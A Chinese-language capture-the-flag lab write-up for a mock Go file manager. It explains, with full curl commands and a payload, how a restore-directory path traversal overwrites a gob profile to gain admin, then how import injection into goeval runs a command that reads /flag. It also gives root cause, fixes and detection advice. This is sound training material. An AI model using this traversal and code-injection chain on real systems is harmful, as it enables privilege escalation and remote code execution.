# 31 配置快照 WriteUp

## 1. 关卡信息

- 系统：Loom Files（Filebrowser v2.32.0 源码锚点，原创页面实现）
- 栈：Go 1.25 / net/http / archive/zip / encoding/gob / goeval
- 容器端口：8080；宿主默认映射 127.0.0.1:18531
- 镜像名：upload-labs-next/loom-31:1
- flag 环境变量：`PALA_FLAG`（平台）/ `LAB_FLAG`（本地），入口写入 `/flag`；未注入时拒绝启动
- 玩家页面：/workspace、/incoming、/operations、/_loom/loom.css

## 2. 环境与启动

- 构建：docker compose -f systems/loom-files/levels/31-config-snapshot/docker/docker-compose.yaml build
- 启动：docker compose -f systems/loom-files/levels/31-config-snapshot/docker/docker-compose.yaml up -d
- 测试：LAB_PORT=18531 bash systems/loom-files/levels/31-config-snapshot/checks/solve.sh
- 清理：docker compose -f systems/loom-files/levels/31-config-snapshot/docker/docker-compose.yaml down -v
- 依赖：Docker 与宿主 python3。测试中的伪造 gob 由镜像内 /usr/local/bin/loom-forge 生成，不要求宿主安装 Go。

## 3. 业务链路

1. 玩家首次访问 /workspace，服务端创建独立团队目录，写入 quick-start.md、incoming/README.txt 和 user.gob。
2. /incoming 保存普通业务文件或 ZIP 快照。直接保存 .gob 与 .go 会被拒绝。
3. 玩家在恢复目标目录中填写 review/latest 等相对目录，服务端把收件箱中的 ZIP 展开到该目录。
4. /operations 默认使用 fmt 包运行集成检查。普通账号资料中的 Power 是 operator，接口返回 403。
5. 快照下载接口会打包当前工作区，其中包含 user.gob。

## 4. 相关源码

- 会话和初始资料：systems/loom-files/levels/31-config-snapshot/src/server.go:90-146。
- 上传扩展名检查：src/server.go:331-375，拒绝 .gob 与 .go。
- ZIP 条目名检查：src/server.go:378-389，条目本身不能含 ..、绝对路径或反斜杠。
- 解压写入：src/server.go:391-439，每个合法条目写入目标目录。
- 恢复目标拼接：src/server.go:442-498；第 457 行把 target 拼到 inbox 后只做 filepath.Clean，没有要求结果仍在 inbox 内。
- 权限读取与集成检查：src/server.go:500-525；第 511 行要求 Power 等于 admin，第 519 行把 pkg 传入 goeval。
- 动态执行依赖：github.com/PaulXu-cn/goeval，commit 6a112934be240f8248928b32bf465bfc4455c667。eval.go:61-72 拼接 import 与代码，eval.go:87-97 写入临时 main.go 并执行 go run。

## 5. 根因

第 457 行把玩家控制的 target 直接拼入恢复目录，因此 target=.. 会让收件箱中的 ZIP 写到 workspace 根目录；ZIP 中的 user.gob 覆盖服务端账号资料后，第 511 行的权限判断通过，第 519 行又把玩家控制的 pkg 交给真实 goeval 拼接成 Go 源码执行。

这不是单独一个 ZIP 条目穿越：条目名 user.gob 是合法的。问题在恢复目标目录本身可以离开收件箱。

## 6. 复现步骤

以下命令以默认 18531 端口为例。

1. 初始化团队并保存会话：

    BASE=http://127.0.0.1:18531
    curl -c /tmp/loom.jar "$BASE/workspace"

2. 验证普通业务。下载快照，上传普通文本文件，并把官方快照恢复到 review/april：

    curl -b /tmp/loom.jar -c /tmp/loom.jar "$BASE/api/snapshot" -o /tmp/loom-snapshot.zip
    printf "release note\n" > /tmp/note.txt
    curl -b /tmp/loom.jar -c /tmp/loom.jar -F "file=@/tmp/note.txt" "$BASE/api/upload"
    curl -b /tmp/loom.jar -c /tmp/loom.jar -F "file=@/tmp/loom-snapshot.zip;filename=team-snapshot.zip" "$BASE/api/upload"
    curl -b /tmp/loom.jar -c /tmp/loom.jar --get --data-urlencode "target=review/april" "$BASE/api/restore"

   期望响应：快照恢复完成：2 个文件已写入 incoming/review/april。

3. 验证负对照。直接上传 user.gob：

    printf "not-a-profile\n" > /tmp/user.gob
    curl -i -b /tmp/loom.jar -c /tmp/loom.jar -F "file=@/tmp/user.gob" "$BASE/api/upload"

   期望：HTTP 400，正文为文件类型不支持。

4. 验证未改资料前的集成检查：

    curl -i -b /tmp/loom.jar "$BASE/api/check?pkg=fmt"

   期望：HTTP 403，正文为当前账号没有执行该检查的权限。

5. 生成 Power=admin 的 gob，并打包成只有一个 user.gob 条目的 ZIP：

    mkdir -p /tmp/loom-31-work
    docker run --rm --entrypoint /usr/local/bin/loom-forge -v /tmp/loom-31-work:/work upload-labs-next/loom-31:1 /work/admin.gob
    python3 - /tmp/loom-31-work/admin.gob /tmp/loom-31-work/override.zip <<PY
    import sys, zipfile
    with zipfile.ZipFile(sys.argv[2], "w", zipfile.ZIP_DEFLATED) as zf:
        zf.write(sys.argv[1], "user.gob")
    PY

6. 上传快照并把恢复目标设为上一级目录：

    curl -b /tmp/loom.jar -c /tmp/loom.jar -F "file=@/tmp/loom-31-work/override.zip;filename=snapshot.zip" "$BASE/api/upload"
    curl -b /tmp/loom.jar -c /tmp/loom.jar --get --data-urlencode "target=.." "$BASE/api/restore"

   期望响应：快照恢复完成：1 个文件已写入 workspace。

7. 先运行普通检查，确认账号资料变化已经生效：

    curl -b /tmp/loom.jar "$BASE/api/check?pkg=fmt"

   期望输出：integration checks completed。

8. 利用 goeval 的 import 拼接读取 /flag。pkg 原始值是：

    "os/exec"
     fmt"
    )

    func init(){
    cmd:=exec.Command("cat","/flag")
    out,_:=cmd.CombinedOutput()
    fmt.Println(string(out))
    }

    var(a="1

   URL 编码后请求：

    PAYLOAD=$(python3 - <<PY
    import urllib.parse
    pkg = "\"os/exec\"\n fmt\"\n)\n\nfunc init(){\ncmd:=exec.Command(\"cat\",\"/flag\")\nout,_:=cmd.CombinedOutput()\nfmt.Println(string(out))\n}\n\nvar(a=\"1"
    print(urllib.parse.quote(pkg, safe=""))
    PY
    )
    curl -b /tmp/loom.jar "$BASE/api/check?pkg=$PAYLOAD"

## 7. flag 获取与验证

本地注入 flag 后，接口输出包含：

    <注入的 flag>
    integration checks completed

自动化测试在首次启动和 down -v 重置后各执行一次上述链路，均从服务响应读取到 LAB_FLAG。

### 验证与结果

checks/solve.sh 断言：页面加载、默认文件、无剧透关键词、快照成员、普通上传、直接 gob 拒绝、ZIP 条目穿越拒绝、初始 403、正常恢复、伪造 gob、target=.. 覆盖、普通检查、import 注入读取 flag、down -v 后重置复测、无残留容器。

## 8. 修复建议

1. 恢复目录必须约束在收件箱内。对 dest 与 inbox 做 filepath.Rel，拒绝 rel 为 .. 或以 ../ 开头的目标。
2. 不要把可上传、可恢复的序列化文件作为权限来源。账号资料应存入受服务端控制的数据库或带强完整性校验的存储。
3. user.gob 即使保留，也应对编码后的数据做签名，并在 Decode 前验证签名。
4. 集成检查不应把请求参数拼入 Go import。使用固定参数、枚举白名单，或完全移除 goeval。
5. 动态检查进程应以无敏感文件权限的低权限身份运行，不挂载 /flag，并加超时、输出大小和资源限制。
6. 对恢复结果返回统一业务消息，错误日志只在服务端记录，避免泄露内部路径和解析细节。

## 9. 与真实来源的差异声明

- 本关机制来自 VNCTF 2023 BabyGo 公开题解：ZIP 覆盖 gob、gob Decode 后权限变化、goeval import 注入三个阶段均保留。
- 本实现不是原赛事镜像。原题使用 Gin、cookie sessions、lancet 与 /tmp/<md5>/；本关使用 Go 标准库、HMAC 团队 Cookie、/data/loom/<team>/ 和 Loom Files 业务页面。
- goeval 使用真实依赖，并固定到 commit 6a112934be240f8248928b32bf465bfc4455c667；该 commit 的 eval.go 原样拼接 import 并执行 go run。
- Loom Files 页面参考 Filebrowser v2.32.0 的 Sidebar、Breadcrumbs、variables 与 header CSS。官方后台截图未取得，页面是按源码信息架构与色值原创实现，不称截图复刻，也不冒称 File Browser 产品。
- flag 只在容器 /flag 中，测试容器绑定 127.0.0.1，未挂载宿主敏感目录。

## 10. 检测与防御视角

- 审计所有解压 API 的目标目录参数，不仅检查 ZIP 条目名，还要检查解压根目录。
- 监控工作区中账号资料文件 mtime 的异常变化。
- 对包含换行、import 结束符、func init 的 pkg 参数告警。
- 在容器层禁止业务进程执行 go、gcc、sh 等构建工具；本关为了复现 goeval 保留了 Go 工具链，真实业务通常不需要。
